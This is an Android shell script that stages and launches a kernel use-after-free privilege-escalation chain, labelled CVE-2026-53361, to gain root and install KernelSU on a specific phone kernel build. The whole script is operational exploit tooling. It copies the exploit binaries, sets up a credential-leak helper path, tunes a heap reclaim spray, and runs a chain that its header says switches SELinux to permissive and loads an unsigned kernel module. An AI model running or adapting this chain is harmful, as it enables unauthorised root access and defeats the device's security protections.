#!/system/bin/sh
# CVE-2026-53361 (g142 / 6.12.58) minimal test runner for this phone.
# Run as Android shell (uid 2000 / Shizuku), e.g. via adb:
#   adb shell sh /data/local/tmp/run_53361.sh
# It stages the matching g142 files and runs the 53361 -> KernelSU chain.
# WARNING: touches a kernel UAF, briefly opens SELinux permissive, loads an
# unsigned module. A lost race can panic/reboot the phone.
set -u
R=${CVE53361_SRC:-/sdcard/Download/DSH-Go/root53361}
D=/data/local/tmp

uid=$(id -u 2>/dev/null)
if [ "$uid" != "2000" ]; then
  echo "RUN53361_ABORT=not_shell uid=${uid:-unknown}"
  exit 1
fi

for f in cve53361 ksu_chain.sh cve53361-post.sh hb-manager.ko ksud-cleanroom ko_patch syms_kernel.txt; do
  [ -f "$R/$f" ] || { echo "RUN53361_ABORT=missing_source file=$f"; exit 1; }
  cp "$R/$f" "$D/$f" || { echo "RUN53361_ABORT=copy_failed file=$f"; exit 1; }
done
chmod 755 "$D/cve53361" "$D/ksu_chain.sh" "$D/cve53361-post.sh" \
          "$D/ksud-cleanroom" "$D/ko_patch"
chmod 644 "$D/hb-manager.ko" "$D/syms_kernel.txt"
# The cred-leak child execs this fixed path directly; without it the leak fails.
cp "$D/cve53361" "$D/cve53361segK"
chmod 755 "$D/cve53361segK"

# The engine has the g142 profile compiled in; it does not accept --profile.
# Keep the profile path absent so ksu_chain.sh uses the default function.
rm -f "$D/cve53361.profile"
export CVE53361_PROFILE="$D/.no-profile"
export CVE53361_MANAGER_PKG="me.weishu.kernelsu"
export CVE53361_KSUD="$D/ksud-cleanroom"
export HB53361_ENGINE="$D/cve53361"
# Pin the reclaim spray to the CPU that actually freed the OOB skb; without
# this the spray assumes CPU0 and often misses (inpage=0 / confirmed=false).
export PURGE_CPU_PIN=1

echo "RUN53361_START enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
sh "$D/ksu_chain.sh"
RC=$?
echo "RUN53361_END rc=$RC enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
exit "$RC"
